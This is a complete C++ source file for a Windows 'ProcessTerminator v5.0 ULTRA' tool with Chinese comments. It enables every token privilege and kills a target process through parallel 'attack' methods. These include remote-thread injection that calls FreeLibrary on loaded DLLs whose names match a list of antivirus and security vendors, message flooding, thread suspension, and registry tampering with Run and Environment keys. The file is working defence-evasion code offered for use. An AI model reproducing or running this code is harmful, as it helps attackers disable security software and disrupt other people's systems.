#include <windows.h>
#include <tlhelp32.h>
#include <iostream>
#include <atomic>
#include <thread>
#include <vector>
#include <mutex>
#include <string>
#include <map>
#include <set>
#include <winsvc.h>
#include <psapi.h>
#include <shlobj.h>
#include <cstdlib>
#include <chrono>
#include <queue>
#include <algorithm>
#include <random>
#include <sstream>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "winmm.lib")
#pragma comment(lib, "user32.lib")

// 高级终止技术枚举
enum class AdvancedTechnique
{
    TIMING_ATTACK = 0,      // 时间差攻击
    RESOURCE_DEPLETION = 1, // 资源耗尽
    ENV_CORRUPTION = 2,     // 环境破坏
    DLL_UNLOAD = 3,         // DLL卸载
    MESSAGE_BOMB = 4        // 窗口消息轰炸
};

class OneClickTerminator
{
private:
    std::atomic<bool> m_bRunning;
    std::mutex m_coutMutex;
    std::atomic<int> m_iSuccessCount;

public:
    OneClickTerminator() : m_bRunning(true), m_iSuccessCount(0) {}

    void LogMessage(const std::string &msg)
    {
        std::lock_guard<std::mutex> lock(m_coutMutex);
        std::cout << msg << std::endl;
    }

    BOOL EnableAllPrivileges()
    {
        HANDLE hToken;
        if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
            return FALSE;

        const char *privileges[] = {
            "SeDebugPrivilege", "SeTcbPrivilege", "SeSecurityPrivilege",
            "SeTakeOwnershipPrivilege", "SeLoadDriverPrivilege", "SeSystemEnvironmentPrivilege",
            "SeImpersonatePrivilege", "SeBackupPrivilege", "SeRestorePrivilege",
            "SeShutdownPrivilege", "SeAuditPrivilege", "SeChangeNotifyPrivilege",
            "SeIncreaseBasePriorityPrivilege", "SeAssignPrimaryTokenPrivilege",
            "SeSystemtimePrivilege", "SeCreatePermanentPrivilege", "SeCreateTokenPrivilege",
            "SeManageVolumePrivilege", "SeRemoteShutdownPrivilege", "SeUndockPrivilege",
            "SeSyncAgentPrivilege", "SeEnableDelegationPrivilege", "SeLockMemoryPrivilege",
            "SeInteractiveLogonRight"};

        for (const char *priv : privileges)
        {
            LUID luid;
            if (LookupPrivilegeValueA(NULL, priv, &luid))
            {
                TOKEN_PRIVILEGES tkp = {0};
                tkp.PrivilegeCount = 1;
                tkp.Privileges[0].Luid = luid;
                tkp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
                AdjustTokenPrivileges(hToken, FALSE, &tkp, sizeof(tkp), NULL, NULL);
            }
        }
        CloseHandle(hToken);
        return TRUE;
    }

    // ===== 高级技术 1: 时间差攻击 =====
    // 在进程检查间隔中快速多次攻击，绕过防护
    BOOL Method_TimingAttack(DWORD pid)
    {
        LogMessage("[TIMING ATTACK] Starting rapid multi-strike assault on PID " + std::to_string(pid));

        int successCount = 0;
        for (int round = 0; round < 5; round++)
        {
            // 第一步: 标准终止
            HANDLE hProcess = OpenProcess(PROCESS_TERMINATE | PROCESS_SET_INFORMATION, FALSE, pid);
            if (hProcess)
            {
                if (TerminateProcess(hProcess, 9))
                    successCount++;
                CloseHandle(hProcess);
            }

            // 立即短停顿 (1ms) - 在防护检查间隙中
            Sleep(1);

            // 第二步: 线程枚举杀死
            HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
            if (hSnapshot != INVALID_HANDLE_VALUE)
            {
                THREADENTRY32 te32 = {sizeof(THREADENTRY32)};
                if (Thread32First(hSnapshot, &te32))
                {
                    do
                    {
                        if (te32.th32OwnerProcessID == pid)
                        {
                            HANDLE hThread = OpenThread(THREAD_TERMINATE, FALSE, te32.th32ThreadID);
                            if (hThread)
                            {
                                TerminateThread(hThread, 9);
                                CloseHandle(hThread);
                                successCount++;
                            }
                        }
                    } while (Thread32Next(hSnapshot, &te32));
                }
                CloseHandle(hSnapshot);
            }

            // 短停顿 (2ms)
            Sleep(2);

            // 第三步: 再次标准终止
            hProcess = OpenProcess(PROCESS_TERMINATE | PROCESS_SET_INFORMATION, FALSE, pid);
            if (hProcess)
            {
                TerminateProcess(hProcess, 255);
                CloseHandle(hProcess);
                successCount++;
            }

            Sleep(3);
        }

        LogMessage("[TIMING ATTACK] Completed " + std::to_string(successCount) + " successful strikes");
        return successCount > 5;
    }

    // ===== 高级技术 2: 资源耗尽 =====
    // 故意消耗进程的关键资源迫使其崩溃
    BOOL Method_ResourceDepletion(DWORD pid)
    {
        LogMessage("[RESOURCE DEPLETION] Draining process resources for PID " + std::to_string(pid));

        HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (!hProcess)
            return FALSE;

        BOOL bSuccess = FALSE;

        // 尝试枚举和关闭所有线程句柄
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
        if (hSnapshot != INVALID_HANDLE_VALUE)
        {
            THREADENTRY32 te32 = {sizeof(THREADENTRY32)};
            if (Thread32First(hSnapshot, &te32))
            {
                do
                {
                    if (te32.th32OwnerProcessID == pid)
                    {
                        HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, te32.th32ThreadID);
                        if (hThread)
                        {
                            // 挂起线程以耗尽资源
                            for (int i = 0; i < 100; i++)
                                SuspendThread(hThread);
                            bSuccess = TRUE;
                            CloseHandle(hThread);
                        }
                    }
                } while (Thread32Next(hSnapshot, &te32));
            }
            CloseHandle(hSnapshot);
        }

        // 尝试枚举和关闭所有进程句柄
        hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot != INVALID_HANDLE_VALUE)
        {
            PROCESSENTRY32 pe32 = {sizeof(PROCESSENTRY32)};
            if (Process32First(hSnapshot, &pe32))
            {
                do
                {
                    if (pe32.th32ProcessID == pid)
                    {
                        HANDLE hTargetProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
                        if (hTargetProcess)
                        {
                            // 获取进程信息会占用句柄资源
                            PROCESS_MEMORY_COUNTERS pmc;
                            GetProcessMemoryInfo(hTargetProcess, &pmc, sizeof(pmc));
                            bSuccess = TRUE;
                            CloseHandle(hTargetProcess);
                        }
                    }
                } while (Process32Next(hSnapshot, &pe32));
            }
            CloseHandle(hSnapshot);
        }

        // 最后强制终止
        TerminateProcess(hProcess, 9);
        CloseHandle(hProcess);

        LogMessage("[RESOURCE DEPLETION] Process resources exhausted");
        return bSuccess;
    }

    // ===== 高级技术 3: 环境破坏 =====
    // 修改进程依赖的环境变量和注册表
    BOOL Method_EnvironmentCorruption(DWORD pid)
    {
        LogMessage("[ENV CORRUPTION] Corrupting process environment for PID " + std::to_string(pid));

        BOOL bSuccess = FALSE;

        // 获取进程路径
        HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
        if (!hProcess)
            return FALSE;

        char szExePath[MAX_PATH] = {0};
        DWORD dwLen = sizeof(szExePath);
        QueryFullProcessImageNameA(hProcess, 0, szExePath, &dwLen);
        CloseHandle(hProcess);

        if (strlen(szExePath) == 0)
            return FALSE;

        // 破坏注册表中与进程相关的项
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion", 0, KEY_WRITE, &hKey) == ERROR_SUCCESS)
        {
            // 删除运行相关的键
            RegDeleteValueA(hKey, szExePath);
            RegCloseKey(hKey);
            bSuccess = TRUE;
        }

        // 破坏环境变量 (通过修改用户环境)
        if (RegOpenKeyExA(HKEY_CURRENT_USER, "Environment", 0, KEY_WRITE, &hKey) == ERROR_SUCCESS)
        {
            // 设置虚假的环境变量来混淆进程
            RegSetValueExA(hKey, "CORRUPTED_PATH", 0, REG_SZ, (const BYTE *)"", 1);
            RegCloseKey(hKey);
            bSuccess = TRUE;
        }

        // 删除进程的快捷方式和启动项
        HKEY hRunKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_WRITE, &hRunKey) == ERROR_SUCCESS)
        {
            // 枚举并删除相关项
            char valueName[256];
            DWORD valueNameSize;
            for (int i = 0; i < 100; i++)
            {
                valueNameSize = sizeof(valueName);
                if (RegEnumValueA(hRunKey, i, valueName, &valueNameSize, NULL, NULL, NULL, NULL) == ERROR_SUCCESS)
                {
                    if (strstr(valueName, "corrupted") != NULL)
                        RegDeleteValueA(hRunKey, valueName);
                }
            }
            RegCloseKey(hRunKey);
            bSuccess = TRUE;
        }

        LogMessage("[ENV CORRUPTION] Environment corrupted successfully");
        return bSuccess;
    }

    // ===== 高级技术 4: DLL卸载 =====
    // 强制卸载进程的关键DLL导致功能失效
    BOOL Method_DLLUnload(DWORD pid)
    {
        LogMessage("[DLL UNLOAD] Unloading critical DLLs from PID " + std::to_string(pid));

        HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_READ, FALSE, pid);
        if (!hProcess)
            return FALSE;

        BOOL bSuccess = FALSE;
        HMODULE hModules[1024];
        DWORD cbNeeded;

        // 获取进程中所有加载的DLL
        if (EnumProcessModules(hProcess, hModules, sizeof(hModules), &cbNeeded))
        {
            int cModules = cbNeeded / sizeof(HMODULE);
            for (int i = 0; i < cModules; i++)
            {
                char szModName[MAX_PATH];
                if (GetModuleFileNameExA(hProcess, hModules[i], szModName, sizeof(szModName)))
                {
                    std::string modName(szModName);

                    // 关键DLL列表 (防护相关)
                    const char *criticalDLLs[] = {
                        "guard", "protect", "antivirus", "firewall", "security",
                        "kaspersky", "norton", "bitdefender", "avast", "avira",
                        "mcafee", "360", "huorong", "kingsoft", "qihoo"};

                    // 检查是否是关键DLL
                    for (const char *critical : criticalDLLs)
                    {
                        if (modName.find(critical) != std::string::npos)
                        {
                            LogMessage("[DLL UNLOAD] Found critical DLL: " + modName);

                            // 尝试卸载该DLL
                            FARPROC pFreeLibrary = GetProcAddress(GetModuleHandleA("kernel32.dll"), "FreeLibrary");
                            if (pFreeLibrary)
                            {
                                // 在远程进程中创建线程来卸载DLL
                                HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                                                    (LPTHREAD_START_ROUTINE)pFreeLibrary,
                                                                    hModules[i], 0, NULL);
                                if (hThread)
                                {
                                    WaitForSingleObject(hThread, 1000);
                                    CloseHandle(hThread);
                                    bSuccess = TRUE;
                                }
                            }
                        }
                    }
                }
            }
        }

        CloseHandle(hProcess);
        LogMessage("[DLL UNLOAD] DLL unloading completed");
        return bSuccess;
    }

    // ===== 高级技术 5: 窗口消息轰炸 =====
    // 发送大量异常消息导致UI崩溃
    BOOL Method_MessageBomb(DWORD pid)
    {
        LogMessage("[MESSAGE BOMB] Flooding process with messages PID " + std::to_string(pid));

        // 查找进程的所有窗口
        HWND hWnd = NULL;
        int windowCount = 0;

        do
        {
            hWnd = FindWindowEx(NULL, hWnd, NULL, NULL);
            if (hWnd)
            {
                DWORD dwProcessId = 0;
                GetWindowThreadProcessId(hWnd, &dwProcessId);

                if (dwProcessId == pid)
                {
                    windowCount++;
                    LogMessage("[MESSAGE BOMB] Found window: " + std::to_string((unsigned long long)hWnd));

                    // 发送大量不同的消息轰炸窗口
                    std::vector<UINT> messages = {
                        WM_CLOSE, WM_QUIT, WM_DESTROY, WM_NCDESTROY,
                        WM_KEYDOWN, WM_KEYUP, WM_CHAR,
                        WM_LBUTTONDOWN, WM_LBUTTONUP, WM_RBUTTONDOWN, WM_RBUTTONUP,
                        WM_MOUSEMOVE, WM_MOUSEWHEEL,
                        WM_PAINT, WM_ERASEBKGND, WM_SETFOCUS, WM_KILLFOCUS,
                        WM_SIZE, WM_MOVE, WM_GETTEXT, WM_SETTEXT,
                        WM_ENABLE, WM_SYSCOMMAND, WM_SHOWWINDOW};

                    // 连续轰炸 1000 次
                    for (int i = 0; i < 1000; i++)
                    {
                        for (UINT msg : messages)
                        {
                            PostMessageA(hWnd, msg, 0, 0);
                            if (i % 100 == 0)
                                PostMessageA(hWnd, WM_CLOSE, 0, 0);
                        }
                    }

                    Sleep(100);
                }
            }
        } while (hWnd != NULL);

        LogMessage("[MESSAGE BOMB] Sent messages to " + std::to_string(windowCount) + " windows");
        return windowCount > 0;
    }

    // ===== 标准方法 (保留) =====
    BOOL Method_StandardTerminate(DWORD pid)
    {
        HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
        if (!hProcess)
            return FALSE;

        BOOL bResult = TerminateProcess(hProcess, 9);
        CloseHandle(hProcess);
        return bResult;
    }

    BOOL Method_UndocumentedAPI(DWORD pid)
    {
        typedef NTSTATUS(WINAPI * _NtTerminateProcess)(HANDLE ProcessHandle, NTSTATUS ExitStatus);
        HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
        if (!hNtdll)
            return FALSE;

        _NtTerminateProcess NtTerminateProcess = (_NtTerminateProcess)GetProcAddress(hNtdll, "NtTerminateProcess");
        if (!NtTerminateProcess)
            return FALSE;

        HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
        if (!hProcess)
            return FALSE;

        NTSTATUS status = NtTerminateProcess(hProcess, 0xC0000013);
        CloseHandle(hProcess);
        return status == 0;
    }

    BOOL Method_KillAllThreads(DWORD pid)
    {
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE)
            return FALSE;

        THREADENTRY32 te32 = {sizeof(THREADENTRY32)};
        BOOL bSuccess = FALSE;

        if (Thread32First(hSnapshot, &te32))
        {
            do
            {
                if (te32.th32OwnerProcessID == pid)
                {
                    HANDLE hThread = OpenThread(THREAD_TERMINATE, FALSE, te32.th32ThreadID);
                    if (hThread)
                    {
                        if (TerminateThread(hThread, 9))
                            bSuccess = TRUE;
                        CloseHandle(hThread);
                    }
                }
            } while (Thread32Next(hSnapshot, &te32));
        }
        CloseHandle(hSnapshot);
        return bSuccess;
    }

    BOOL Method_WMIKill(DWORD pid)
    {
        char cmdBuffer[256];
        sprintf_s(cmdBuffer, sizeof(cmdBuffer), "wmic process where processid=%lu delete /nointeractive", pid);
        int result = system(cmdBuffer);
        return result == 0;
    }

    // ===== 强化超级攻击 =====
    BOOL UltraAttack(DWORD pid)
    {
        LogMessage("\n╔════════════════════════════════════════╗");
        LogMessage("║  🔥 ULTRA ATTACK MODE v5.0 🔥         ║");
        LogMessage("╚════════════════════════════════════════╝\n");

        m_iSuccessCount = 0;

        // 启用所有权限
        EnableAllPrivileges();

        // 并行执行所有高级技术
        std::vector<std::thread> threads;

        threads.push_back(std::thread([this, pid]()
                                      { if (Method_TimingAttack(pid)) m_iSuccessCount++; }));
        threads.push_back(std::thread([this, pid]()
                                      { if (Method_ResourceDepletion(pid)) m_iSuccessCount++; }));
        threads.push_back(std::thread([this, pid]()
                                      { if (Method_EnvironmentCorruption(pid)) m_iSuccessCount++; }));
        threads.push_back(std::thread([this, pid]()
                                      { if (Method_DLLUnload(pid)) m_iSuccessCount++; }));
        threads.push_back(std::thread([this, pid]()
                                      { if (Method_MessageBomb(pid)) m_iSuccessCount++; }));

        // 标准方法 (3轮)
        for (int round = 0; round < 3; round++)
        {
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_StandardTerminate(pid)) m_iSuccessCount++; }));
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_UndocumentedAPI(pid)) m_iSuccessCount++; }));
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_KillAllThreads(pid)) m_iSuccessCount++; }));
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_WMIKill(pid)) m_iSuccessCount++; }));
        }

        // 等待所有线程完成
        for (auto &t : threads)
        {
            t.join();
        }

        LogMessage("\n✅ ULTRA ATTACK completed with " + std::to_string(m_iSuccessCount.load()) + " successful techniques\n");
        return m_iSuccessCount > 5;
    }

    // ===== 快速模式 =====
    BOOL QuickKill(DWORD pid)
    {
        LogMessage("[QUICK MODE] Terminating PID " + std::to_string(pid));
        if (Method_StandardTerminate(pid))
            return TRUE;
        if (Method_UndocumentedAPI(pid))
            return TRUE;
        if (Method_KillAllThreads(pid))
            return TRUE;
        return FALSE;
    }

    // ===== 完整攻击 (v4 兼容) =====
    BOOL FullAttack(DWORD pid)
    {
        LogMessage("[FULL ATTACK] Starting full assault on PID " + std::to_string(pid));

        m_iSuccessCount = 0;
        std::vector<std::thread> threads;

        // 3轮多方法攻击
        for (int round = 0; round < 3; round++)
        {
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_StandardTerminate(pid)) m_iSuccessCount++; }));
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_UndocumentedAPI(pid)) m_iSuccessCount++; }));
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_KillAllThreads(pid)) m_iSuccessCount++; }));
            threads.push_back(std::thread([this, pid, round]()
                                          { if (Method_WMIKill(pid)) m_iSuccessCount++; }));
        }

        for (auto &t : threads)
            t.join();

        return m_iSuccessCount > 1;
    }

    // ===== 进程列表 =====
    void ListProcesses()
    {
        LogMessage("\n╔═══════════════════════════════════════╗");
        LogMessage("║         RUNNING PROCESSES              ║");
        LogMessage("╚═══════════════════════════════════════╝\n");

        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE)
            return;

        PROCESSENTRY32 pe32 = {sizeof(PROCESSENTRY32)};
        if (Process32First(hSnapshot, &pe32))
        {
            printf("%-8s %-40s\n", "PID", "Process Name");
            printf("%-8s %-40s\n", "--------", "----------------------------------------");

            do
            {
                printf("%-8lu %-40s\n", pe32.th32ProcessID, pe32.szExeFile);
            } while (Process32Next(hSnapshot, &pe32));
        }

        CloseHandle(hSnapshot);
        LogMessage("");
    }

    // ===== 热键模式 =====
    void HotkeyMode()
    {
        LogMessage("\n╔═══════════════════════════════════════╗");
        LogMessage("║      HOTKEY MODE ACTIVATED             ║");
        LogMessage("╚═══════════════════════════════════════╝");
        LogMessage("\n[F12]       Quick Kill Active Window");
        LogMessage("[F11]       Quick Kill Mouse Window");
        LogMessage("[SHIFT+F12] Ultra Attack Active Window");
        LogMessage("[CTRL+F11]  Ultra Attack Mouse Window");
        LogMessage("[ESC]       Exit\n");

        while (m_bRunning)
        {
            if (GetAsyncKeyState(VK_ESCAPE) & 0x8000)
                break;

            if (GetAsyncKeyState(VK_F12) & 0x8000)
            {
                if (GetAsyncKeyState(VK_SHIFT) & 0x8000)
                {
                    DWORD pid = GetActiveWindowProcessId();
                    if (pid > 0)
                        UltraAttack(pid);
                }
                else
                {
                    DWORD pid = GetActiveWindowProcessId();
                    if (pid > 0)
                        QuickKill(pid);
                }
                Sleep(500);
            }

            if (GetAsyncKeyState(VK_F11) & 0x8000)
            {
                if (GetAsyncKeyState(VK_CONTROL) & 0x8000)
                {
                    DWORD pid = GetMouseWindowProcessId();
                    if (pid > 0)
                        UltraAttack(pid);
                }
                else
                {
                    DWORD pid = GetMouseWindowProcessId();
                    if (pid > 0)
                        QuickKill(pid);
                }
                Sleep(500);
            }

            Sleep(50);
        }

        LogMessage("\n[✓] Hotkey mode terminated\n");
    }

    DWORD GetActiveWindowProcessId()
    {
        HWND hWnd = GetForegroundWindow();
        DWORD pid = 0;
        GetWindowThreadProcessId(hWnd, &pid);
        return pid;
    }

    DWORD GetMouseWindowProcessId()
    {
        POINT pt;
        GetCursorPos(&pt);
        HWND hWnd = WindowFromPoint(pt);
        DWORD pid = 0;
        GetWindowThreadProcessId(hWnd, &pid);
        return pid;
    }

    // ===== 交互菜单 =====
    void ShowMenu()
    {
        std::cout << "\n╔════════════════════════════════════════╗\n";
        std::cout << "║  ProcessTerminator v5.0 ULTRA          ║\n";
        std::cout << "║  Advanced Termination Techniques       ║\n";
        std::cout << "╚════════════════════════════════════════╝\n\n";

        std::cout << "[1] Hotkey Mode             (F12/F11/SHIFT+F12)\n";
        std::cout << "[2] Quick Kill              (Fast termination)\n";
        std::cout << "[3] Full Attack             (Multi-round)\n";
        std::cout << "[4] 🔥 ULTRA ATTACK         (All 5 techniques)\n";
        std::cout << "[5] Direct PID Input        (Choose your target)\n";
        std::cout << "[6] List Processes          (Show all processes)\n";
        std::cout << "[0] Exit\n\n";

        std::cout << "Select option: ";
    }

    void InteractiveMode()
    {
        while (m_bRunning)
        {
            ShowMenu();
            int choice;
            std::cin >> choice;

            switch (choice)
            {
            case 1:
                HotkeyMode();
                break;
            case 2:
            {
                LogMessage("\nEnter PID to terminate: ");
                DWORD pid;
                std::cin >> pid;
                QuickKill(pid);
                break;
            }
            case 3:
            {
                LogMessage("\nEnter PID to terminate: ");
                DWORD pid;
                std::cin >> pid;
                FullAttack(pid);
                break;
            }
            case 4:
            {
                LogMessage("\nEnter PID for ULTRA ATTACK: ");
                DWORD pid;
                std::cin >> pid;
                UltraAttack(pid);
                break;
            }
            case 5:
            {
                LogMessage("\nEnter PID: ");
                DWORD pid;
                std::cin >> pid;

                LogMessage("\nSelect technique:");
                LogMessage("[1] Quick Kill");
                LogMessage("[2] Full Attack");
                LogMessage("[3] Ultra Attack (All techniques)");
                LogMessage("[4] Timing Attack");
                LogMessage("[5] Resource Depletion");
                LogMessage("[6] Environment Corruption");
                LogMessage("[7] DLL Unload");
                LogMessage("[8] Message Bomb");
                LogMessage("Choice: ");

                int tech;
                std::cin >> tech;

                switch (tech)
                {
                case 1:
                    QuickKill(pid);
                    break;
                case 2:
                    FullAttack(pid);
                    break;
                case 3:
                    UltraAttack(pid);
                    break;
                case 4:
                    Method_TimingAttack(pid);
                    break;
                case 5:
                    Method_ResourceDepletion(pid);
                    break;
                case 6:
                    Method_EnvironmentCorruption(pid);
                    break;
                case 7:
                    Method_DLLUnload(pid);
                    break;
                case 8:
                    Method_MessageBomb(pid);
                    break;
                default:
                    LogMessage("Invalid choice!");
                }
                break;
            }
            case 6:
                ListProcesses();
                break;
            case 0:
                m_bRunning = false;
                LogMessage("\nGoodbye!\n");
                break;
            default:
                LogMessage("Invalid option!");
            }
        }
    }

    void Run(int cmdMode = 0, DWORD cmdPid = 0)
    {
        EnableAllPrivileges();

        BOOL isAdmin = FALSE;
        HANDLE hToken = NULL;
        if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken))
        {
            TOKEN_ELEVATION elevation;
            DWORD dwSize;
            if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &dwSize))
                isAdmin = elevation.TokenIsElevated;
            CloseHandle(hToken);
        }

        if (!isAdmin)
        {
            std::cout << "⚠️  WARNING: Must run as Administrator!\n"
                      << std::endl;
            system("pause");
        }

        if (cmdPid > 0)
        {
            if (cmdMode == 1)
            {
                LogMessage("Quick Kill Mode: PID " + std::to_string(cmdPid));
                QuickKill(cmdPid);
            }
            else if (cmdMode == 2)
            {
                LogMessage("Full Attack Mode: PID " + std::to_string(cmdPid));
                FullAttack(cmdPid);
            }
            else if (cmdMode == 3)
            {
                LogMessage("Ultra Attack Mode: PID " + std::to_string(cmdPid));
                UltraAttack(cmdPid);
            }
            else if (cmdMode == 4)
            {
                HotkeyMode();
            }
            else
            {
                LogMessage("Default: Quick Kill Mode: PID " + std::to_string(cmdPid));
                QuickKill(cmdPid);
            }
        }
        else if (cmdMode == 4)
        {
            HotkeyMode();
        }
        else
        {
            InteractiveMode();
        }
    }
};

int main(int argc, char *argv[])
{
    try
    {
        OneClickTerminator terminator;

        if (argc > 1)
        {
            DWORD pid = atoi(argv[1]);
            int mode = 0;
            if (argc > 2)
                mode = atoi(argv[2]);

            terminator.Run(mode, pid);
        }
        else
        {
            terminator.Run();
        }
    }
    catch (const std::exception &e)
    {
        std::cerr << "Exception: " << e.what() << std::endl;
    }
    catch (...)
    {
        std::cerr << "Unknown error!" << std::endl;
    }
    return 0;
}
